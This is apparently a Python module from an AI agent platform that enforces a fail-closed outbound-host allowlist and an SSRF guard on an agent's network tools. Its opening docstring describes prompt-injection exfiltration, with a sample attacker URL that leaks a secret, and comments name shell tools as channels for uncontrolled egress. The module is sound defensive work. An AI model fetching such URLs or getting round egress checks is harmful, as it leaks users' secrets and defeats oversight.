"""Per-run egress allowlist (ADR 0003 §3c, AC-2) — Inc 5.

A tool-capable agent run carries a *network policy*: the set of outbound
hosts (optionally path-scoped) its network-capable tools may reach. This
is the MVP's central prompt-injection-exfiltration defense — a model that
is tricked into fetching `http://attacker/?leak=<secret>` must be stopped
at the egress boundary, not trusted to behave.

Two pieces:

  * `NetworkPolicy` — built from a run's `allow_outbound` spec. `check(url)`
    returns `Allow(rule_id)` or `Deny(reason)`. **Fail-closed:** an empty
    or absent allowlist denies everything; an unresolvable target denies.

  * `tool_targets(name, kwargs)` — the SET of every URL a tool call could
    reach, BEFORE the handler runs. Critically, a tool's real egress host
    is often NOT a single predictable value:
      - `fetch_url(url=...)` → the one URL the model gave.
      - `web_search` → resolved at CALL time inside `web_search_premium`
        with a fallback chain, so it may hit DuckDuckGo OR Perplexity OR
        Gemini. All are *possible* → all are returned.
      - `get_weather` → tries https then falls back to plain http on the
        same host, so BOTH schemes are possible targets.
    We cannot predict which branch the handler will take, so we enumerate
    every branch. A network-capable tool we can't resolve at all returns
    an empty set → the caller denies (fail-closed).

`NetworkPolicy.authorize(name, kwargs)` is the decision used at the
chokepoint: a tool is allowed ONLY IF **every** possible target passes
`check()`. This is the load-bearing correctness property (AC-2): a run
that allowlists only duckduckgo.com must NOT be able to run `web_search`
if that call could instead reach api.perplexity.ai. Requiring the full
superset closes the confused-deputy gap and keeps the audit event honest.

Enforcement lives at the `ScopedToolManager.execute_tool` chokepoint
(the same single point Inc 4 established): the grant check runs first,
then — if the tool is network-capable — `authorize`. Non-network tools
(`read_file`, `grep`, …) are never gated by the policy.

Why the chokepoint and not per-handler: the web tools call
`urllib.request.urlopen` inline, `web_search` goes through premium SDKs
or the separate `ddgs` program, and the premium dispatch picks a backend at call
time — there is no single socket we can wrap and no single host we can
predict. The execute boundary is the one place every call passes through
with its args still visible, and the superset check makes the
unpredictable backend safe.
"""

from __future__ import annotations

import ipaddress
import os
import socket
import time
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any, Union
from urllib.parse import urlparse

from ...common.logger import get_logger

#: Module import, not `from ... import get_execution_task_config`: the
#: attribute is resolved at CALL time so tests patching
#: `config.execution.<name>` on the source module still take effect. That
#: was the only reason this used to be a function-level import.
from ...config import execution as _execution

logger = get_logger("tui")

# SSRF-guard DNS memoization (Gemini review #1). The guard re-resolves the same
# allowlisted host on EVERY network tool call; a fresh sync getaddrinfo each
# time accumulates into event-loop blocking across a run's calls. Cache the
# {host: is_blocked} verdict for a short window so repeated checks do zero DNS.
# Short TTL so a host that later starts resolving to a private IP (re-binding /
# infra change) is re-evaluated promptly — the cache is an optimization, not a
# security boundary (the DNS-rebinding TOCTOU is already out of scope, tier-d).
_RESOLVE_TTL_S = 30.0
_resolve_cache: dict[str, tuple[float, bool]] = {}


def _is_blocked_ip(ip_str: str) -> bool:
    """True if an IP literal is loopback / private / link-local / reserved.

    Application-layer SSRF mitigation (v1.19.0 Item 37f): even an allowlisted
    *name* must not resolve to a local/internal address. NOTE: this does NOT
    defend against DNS rebinding (the TOCTOU between this check and the
    socket connect) — that needs network-layer enforcement and lands with
    the tier-d OS-isolation work. It DOES close the easy misconfig / direct
    private-IP / name-points-at-localhost surface.
    """
    try:
        ip = ipaddress.ip_address(ip_str)
    except ValueError:
        return False
    return (
        ip.is_loopback
        or ip.is_private
        or ip.is_link_local
        or ip.is_reserved
        or ip.is_unspecified
        or ip.is_multicast
    )


def _host_resolves_to_blocked_ip(host: str) -> bool:
    """True if `host` is, or DNS-resolves to, a blocked (local/internal) IP.

    Best-effort: a resolution failure is treated as NOT blocked here (the
    subsequent connect will fail anyway, and we must not deny a transient DNS
    hiccup against a legitimately allowlisted host). The allowlist match has
    already happened by the time this is consulted — this only *subtracts*
    local/internal targets, never adds reach.
    """
    if not host:
        return False
    # Direct IP literal in the URL — decided without DNS (and not cached).
    if _is_blocked_ip(host):
        return True
    # Memoized verdict within the TTL window (Gemini review #1).
    now = time.monotonic()
    hit = _resolve_cache.get(host)
    if hit is not None and (now - hit[0]) < _RESOLVE_TTL_S:
        return hit[1]
    try:
        infos = socket.getaddrinfo(host, None)
    except (socket.gaierror, OSError, UnicodeError):
        # Best-effort: a transient failure is NOT blocked (the connect fails
        # anyway). Don't cache a failure — retry the lookup next call.
        return False
    blocked = any(
        info[4] and _is_blocked_ip(str(info[4][0])) for info in infos
    )
    _resolve_cache[host] = (now, blocked)
    return blocked


# Network-capable builtins and the SET of URLs each could reach. The value
# is either a kwarg reference (the model supplies the URL) or a fixed list of
# every host the handler might hit across its dispatch + fallback branches.
#
#   ("kwarg", name) → one target: the URL in kwargs[name]
#   ("fixed", [urls]) → these exact targets, ALL of which must be allowed
#
# web_search dispatches to a premium backend chosen at call time
# (web_premium.get_premium_search_provider) with a Perplexity→Gemini→DDG
# fallback chain — so its possible egress is the UNION of all of them. A run
# must allowlist every one to be permitted web_search (superset rule), else
# it could exfiltrate through an unallowlisted backend.
#
# get_weather is https-only as of v1.19.1 (ADR 0009 §2 / Item 52): the old
# plain-http wttr.in fallback made the tool un-allowlistable under the
# all-or-nothing rule, so it was removed from the handler AND this map.
# Reliability fallback is Open-Meteo in the tool chain, not a scheme
# downgrade.
#
# A tool NOT in this map is non-network: the policy ignores it. A tool here
# whose targets can't be resolved → empty set → denied (fail-closed).

# Shell-execution tools run ARBITRARY commands (curl, pip, Invoke-WebRequest,
# git clone, a python urllib one-liner …). Their egress is unknowable to a
# host/path allowlist, so AC-2 cannot contain them — only the deferred OS
# isolation tier (ADR 0003 §3 tier-d) can. They are therefore NOT grantable to
# a tool-capable agent run in the MVP: the route rejects such a grant up front,
# and ScopedToolManager refuses to run them whenever an egress policy is active
# (defense-in-depth). Kept here (the egress module) so the network-confinement
# concepts live in one place; agent_scoped_tools imports it.
SHELL_TOOL_NAMES = frozenset({"execute_shell_command"})


def grant_has_shell(grant) -> bool:
    """True if a capability grant includes any shell-execution tool."""
    return bool(set(grant or []) & SHELL_TOOL_NAMES)


# web_search picks a backend at CALL time (web_premium.web_search_premium).
# The backend catalog + the ONE resolver both modules consult live in the
# `search.resolver` leaf module (ADR 0009 step ④, moved under
# `ppxai/engine/search/` by ADR 0014 step 1): the historical names below
# are re-exports so existing readers/tests keep working. Q5 semantics: in
# "auto" AND in plain-`preferred` (ordering) mode the chain may hit ANY
# backend, so the superset must be granted (confused-deputy defense); only an
# explicit `strict: true` pins the chain to one backend and narrows the
# egress set to its host(s).

from ..search.resolver import (  # noqa: E402  (leaf module, no cycle)
    ALL_HOSTS as _WEB_SEARCH_ALL_HOSTS,
)
from ..search.resolver import (  # noqa: E402  (leaf module, no cycle)
    resolve_web_search_backend,
)

# get_weather's key-free direct backends. wttr.in is tried first; Open-Meteo
# (v1.19.1) is the reliable fallback tier tried BEFORE any premium web search.
# Both are always in the egress superset since neither needs a key.
_WEATHER_OPENMETEO_HOSTS: list[str] = [
    "https://api.open-meteo.com/",
    "https://geocoding-api.open-meteo.com/",
]

_NETWORK_TOOLS: dict[str, tuple[str, Any]] = {
    "fetch_url": ("kwarg", "url"),
    "web_search": ("fixed", _WEB_SEARCH_ALL_HOSTS),
    # v1.19.1 (ADR 0009 §2 / Item 52): https-only — the handler's plain-http
    # fallback was removed (an always-denied scheme must never gate a tool).
    "get_weather": ("fixed", ["https://wttr.in/"] + _WEATHER_OPENMETEO_HOSTS),
}


def pinned_web_search_backend(provider_name: str | None = None) -> str | None:
    """The single backend web_search is HARD-pinned to, or None.

    ADR 0009 step ④ / Q5: delegates to the shared resolver. A pin now exists
    ONLY under an effective `strict: true` in the resolved scope — a plain
    concrete `preferred` is an ORDERING (fallback chain intact, full egress
    superset), which is the Q5 behavior change release-noted for v1.19.1.
    The keyless fail-safe lives in the resolver (a preferred backend without
    its API key is no preference at all).
    """
    res = resolve_web_search_backend(provider_name)
    return res.preferred if res.strict else None


@dataclass(frozen=True)
class Allow:
    rule_id: str  # index/host of the matched rule — for audit (allowlist_rule_id)


@dataclass(frozen=True)
class Deny:
    reason: str  # human-readable, surfaced in the NETWORK_POLICY_DENIED event


Decision = Union[Allow, Deny]


@dataclass(frozen=True)
class ToolDecision:
    """A whole-tool-call verdict (from `NetworkPolicy.authorize`), carrying the
    audit fields the chokepoint emits. Unlike `check`'s per-URL `Decision`,
    this reflects the superset rule over a tool's full egress set."""

    allowed: bool
    target_host: str
    target_path: str
    rule_id: str | None  # allowlist_rule_id for audit (None on deny)
    reason: str
    # All hosts the tool could reach that PASSED the allowlist (the full
    # superset, not just targets[0]). For a multi-backend tool (web_search →
    # DDG/Perplexity/Gemini) the handler picks one at call time, so the audit
    # event must record every approved candidate — logging only the first
    # masks which backend was actually hit (secondary review 2026-06-16,
    # Item 37h). Empty on deny. Defaulted so existing call sites stay valid.
    approved_targets: tuple[str, ...] = ()


@dataclass(frozen=True)
class _Rule:
    """One normalized allowlist entry: a host matcher + optional path prefixes."""

    host: str                 # exact host or "*.suffix" single-label glob
    paths: tuple[str, ...]    # path prefixes; empty = any path
    rule_id: str              # stable id for audit (the index)

    def matches_host(self, host: str) -> bool:
        if self.host.startswith("*."):
            suffix = self.host[1:]  # ".wikipedia.org"
            # single-label glob, suffix-anchored: en.wikipedia.org matches,
            # a.b.wikipedia.org does NOT (one label), and
            # wikipedia.org.evil.com does NOT (suffix anchor).
            if not host.endswith(suffix):
                return False
            label = host[: -len(suffix)]
            return bool(label) and "." not in label
        return host == self.host

    def matches_path(self, path: str) -> bool:
        if not self.paths:
            return True
        # Segment-anchored prefix: an allowlist entry "/repos/octocat" permits
        # "/repos/octocat" and "/repos/octocat/..." but NOT the sibling
        # "/repos/octocat-private". A bare str.startswith would over-match the
        # sibling and leak egress to an unintended path on an allowlisted host.
        for p in self.paths:
            boundary = p if p.endswith("/") else p + "/"
            if path == p or path.startswith(boundary):
                return True
        return False


def is_network_tool(name: str) -> bool:
    """True if this tool makes outbound requests (so the policy applies)."""
    return name in _NETWORK_TOOLS


def tool_targets(
    name: str,
    kwargs: dict,
    provider_name: str | None = None,
    egress_allows: Callable[[str], bool] | None = None,
) -> list[str]:
    """Every URL a network-capable tool call could reach (its egress set).

    Returns a list of candidate URLs. Empty list = the tool is
    network-capable but its target(s) can't be resolved → the caller must
    fail-closed (deny). For non-network tools, callers should not call this
    (guard with is_network_tool).

    `provider_name` (step ④): the run's provider context, threaded from the
    constructing route via `NetworkPolicy` — a per-provider
    `web_search.preferred`/`strict` tuple resolves HERE with the same answer
    the call-time chain uses, so the enumerated egress set and the host
    actually contacted can no longer diverge.

    `egress_allows` (Item 59): the run's own host-predicate. For web_search it
    narrows the resolver's candidate backends to those the run may actually
    reach, so the enumerated superset matches the narrowed chain — a soft
    `preferred:perplexity` + perplexity-only task allowlist no longer denies
    the whole call over the unreachable DDG fallback. Pure narrowing (never
    widens); `authorize()` still fail-closes over whatever survives.
    """
    spec = _NETWORK_TOOLS.get(name)
    if spec is None:
        return []
    kind, ref = spec
    if kind == "fixed":
        # web_search: the shared resolver's effective egress set — the full
        # superset in auto/ordering mode, the pinned backend's host(s) only
        # under an effective `strict` pin (web_premium consults the SAME
        # resolver and forbids cross-backend fallback when strict, keeping
        # this honest).
        if name == "web_search":
            return list(
                resolve_web_search_backend(
                    provider_name, egress_allows=egress_allows
                ).egress_hosts
            )
        # get_weather (v1.19.1): the chain is wttr.in → Open-Meteo → premium
        # search. wttr.in is tried first, Open-Meteo (key-free) is the reliable
        # fallback, and a premium web-search backend is the LAST resort when a
        # key is present. The honest egress superset is therefore wttr.in +
        # Open-Meteo (always) + the premium hosts (when keyed). Not narrowed by
        # `preferred` — that knob governs SEARCH, not weather.
        elif name == "get_weather":
            targets = list(ref)  # wttr.in https+http + Open-Meteo (static list)
            if os.getenv("PERPLEXITY_API_KEY"):
                targets.append("https://api.perplexity.ai/")
            if os.getenv("GEMINI_API_KEY"):
                targets.append("https://generativelanguage.googleapis.com/")
            return targets
        return list(ref)
    # kind == "kwarg": the URL is whatever the model passed (single target)
    raw = kwargs.get(ref)
    if not isinstance(raw, str) or not raw.strip():
        return []
    return [raw.strip()]


class NetworkPolicy:
    """Per-run egress allowlist. Deny-by-default, fail-closed.

    Built from a run's `allow_outbound`, a list whose entries are either:
      * a bare host string         → exact host, any path
      * {"host": "...", "paths"?: [...]}  → host (exact or "*.suffix"), path prefixes

    `check(url)` is called at the execute chokepoint for every
    network-capable tool, before the request fires.
    """

    def __init__(
        self,
        allow_outbound: list | None = None,
        provider_name: str | None = None,
    ) -> None:
        # Step ④: the run's provider context — threaded into tool_targets()
        # by authorize() so per-provider backend tuples resolve consistently
        # at the egress chokepoint. None = global scope (the pre-④ behavior).
        self.provider_name = provider_name
        self._rules: list[_Rule] = []
        for i, entry in enumerate(allow_outbound or []):
            if isinstance(entry, str):
                host, paths = entry, ()
            elif isinstance(entry, dict):
                host = entry.get("host")
                raw_paths = entry.get("paths") or []
                paths = tuple(p for p in raw_paths if isinstance(p, str))
            else:
                logger.warning(f"NetworkPolicy: ignoring malformed rule {entry!r}")
                continue
            if not isinstance(host, str) or not host:
                logger.warning(f"NetworkPolicy: ignoring rule with no host: {entry!r}")
                continue
            self._rules.append(_Rule(host=host.lower(), paths=paths, rule_id=str(i)))

    @property
    def is_empty(self) -> bool:
        return not self._rules

    def allows_host(self, host: str) -> bool:
        """Pure host-level check (no scheme/path/DNS): does any rule match?

        Used by the ADR 0009 Q3 ceiling intersection, which compares
        allowlist ENTRIES against a ceiling — there is no URL yet, so the
        https-only and SSRF guards in `check()` don't apply here (they still
        run at the execute chokepoint on the surviving entries).
        """
        h = (host or "").lower()
        return bool(h) and any(rule.matches_host(h) for rule in self._rules)

    def check(self, url: str | None) -> Decision:
        """Allow only if the URL matches a rule. Fail-closed otherwise."""
        if not url:
            return Deny("no resolvable target host")
        parsed = urlparse(url)
        # MVP: https-only. A target must carry an explicit https scheme — a
        # bare/empty scheme is rejected (v1.19.0 Item 37f tightening; the old
        # behavior also allowed "" which let scheme-relative inputs slip the
        # http-block). The read-only research profile only needs https GETs.
        if parsed.scheme != "https":
            return Deny(f"scheme {parsed.scheme!r} not allowed (https only)")
        host = (parsed.hostname or "").lower()
        if not host:
            return Deny(f"unparseable target host in {url!r}")
        path = parsed.path or "/"
        for rule in self._rules:
            if rule.matches_host(host):
                if not rule.matches_path(path):
                    return Deny(
                        f"path {path!r} not in allowed prefixes "
                        f"{list(rule.paths)} for host {host!r}"
                    )
                # AC-2 SSRF mitigation (Item 37f): an allowlisted name must
                # not resolve to a loopback/private/link-local address. Checked
                # only AFTER the host+path match so the (network) DNS lookup
                # runs solely for an otherwise-permitted target. Memoized with a
                # short TTL (Gemini review #1) so repeated checks for the same
                # host do no DNS — keeping the one-time sync lookup from
                # accumulating into event-loop blocking across a run's calls.
                if _host_resolves_to_blocked_ip(host):
                    return Deny(
                        f"host {host!r} resolves to a private/loopback address "
                        f"(blocked: SSRF guard)"
                    )
                return Allow(rule.rule_id)
        return Deny(f"host {host!r} not in egress allowlist")

    def authorize(self, name: str, kwargs: dict) -> ToolDecision:
        """Decide a network-capable tool call against the policy.

        The tool is ALLOWED only if EVERY URL it could reach (its full egress
        set from `tool_targets`) passes `check()`. This superset rule is the
        AC-2 correctness property: a tool whose backend is chosen at call time
        (e.g. web_search → DDG/Perplexity/Gemini) must have ALL branches
        allowlisted, so a run can never reach an unallowlisted host by taking
        a different branch than the one we'd guess.

        Returns a ToolDecision carrying the allow/deny verdict plus the
        target host/path/rule used for the audit event. On deny, the host/
        path reported is the FIRST disallowed target (the reason it failed).
        """
        # Item 59: pass THIS run's host-predicate so web_search's enumerated
        # superset is narrowed to the backends the run may actually reach.
        # Without it, a soft `preferred:perplexity` enumerates DDG too, and a
        # perplexity-only task allowlist then denies the whole call over the
        # unreachable fallback. Narrowing only removes hosts we'd deny anyway —
        # never a bypass (allows_host is the same predicate check() enforces).
        targets = tool_targets(
            name, kwargs,
            provider_name=self.provider_name,
            egress_allows=self.allows_host,
        )
        if not targets:
            return ToolDecision(False, "", "", None, "no resolvable target host")
        first_allow_rule: str | None = None
        for url in targets:
            decision = self.check(url)
            if isinstance(decision, Deny):
                parsed = urlparse(url)
                return ToolDecision(
                    allowed=False,
                    target_host=parsed.hostname or "",
                    target_path=parsed.path or "",
                    rule_id=None,
                    reason=decision.reason,
                )
            if first_allow_rule is None:
                first_allow_rule = decision.rule_id
        # Every target passed. target_host/path keep the FIRST target for
        # back-compat, but approved_targets carries ALL approved hosts so the
        # audit event records the full superset — not just whichever backend
        # we happened to enumerate first (Item 37h).
        parsed = urlparse(targets[0])
        approved_hosts = tuple(
            dict.fromkeys(  # de-dup, preserve order
                (urlparse(u).hostname or "") for u in targets
            )
        )
        return ToolDecision(
            allowed=True,
            target_host=parsed.hostname or "",
            target_path=parsed.path or "",
            rule_id=first_allow_rule,
            reason=(
                "matched egress allowlist"
                if len(targets) == 1
                else f"all {len(targets)} possible targets in allowlist"
            ),
            approved_targets=approved_hosts,
        )


def apply_egress_ceiling(network: list) -> tuple[list, list]:
    """Intersect a run's assembled allowlist with `execution.egress_ceiling`
    (ADR 0009 sign-off Q3 — step ③).

    Returns `(kept, stripped)`. The ceiling is config-only and intersective:
    unset → no cap (`(network, [])` unchanged); set → every entry of the
    run's list survives only if the ceiling permits its host. A run can
    never widen past it, and this runs at allowlist-ASSEMBLY time (every
    launch site), so a stripped host is visible before the run starts —
    the Q3 enrichment fail-fast is the caller's job, since only the caller
    knows whether the run is enriched.

    Matching: a string entry (or `{host, paths}` dict) survives if its host
    matches any ceiling rule (exact or the ceiling's own `*.suffix` glob). A
    GLOB entry in the run's list survives only when the ceiling states the
    identical entry — a ceiling cannot safely subsume a wider glob, so the
    conservative (fail-closed) reading strips it.

    Raises ValueError on a malformed ceiling (a security cap must fail
    loud, never open) — callers at the trust boundary map it to a 4xx.
    """

    ceiling = _execution.get_execution_egress_ceiling()  # ValueError on malformed
    if ceiling is None:
        return list(network or []), []
    policy = NetworkPolicy(ceiling)
    literal = {e for e in ceiling if isinstance(e, str)}
    kept: list = []
    stripped: list = []
    for entry in network or []:
        if isinstance(entry, str):
            ok = entry in literal or (
                not entry.startswith("*.") and policy.allows_host(entry)
            )
        elif isinstance(entry, dict):
            host = str(entry.get("host") or "")
            ok = bool(host) and (
                host in literal
                or (not host.startswith("*.") and policy.allows_host(host))
            )
        else:
            ok = False  # malformed entries never survive a cap
        (kept if ok else stripped).append(entry)
    return kept, stripped
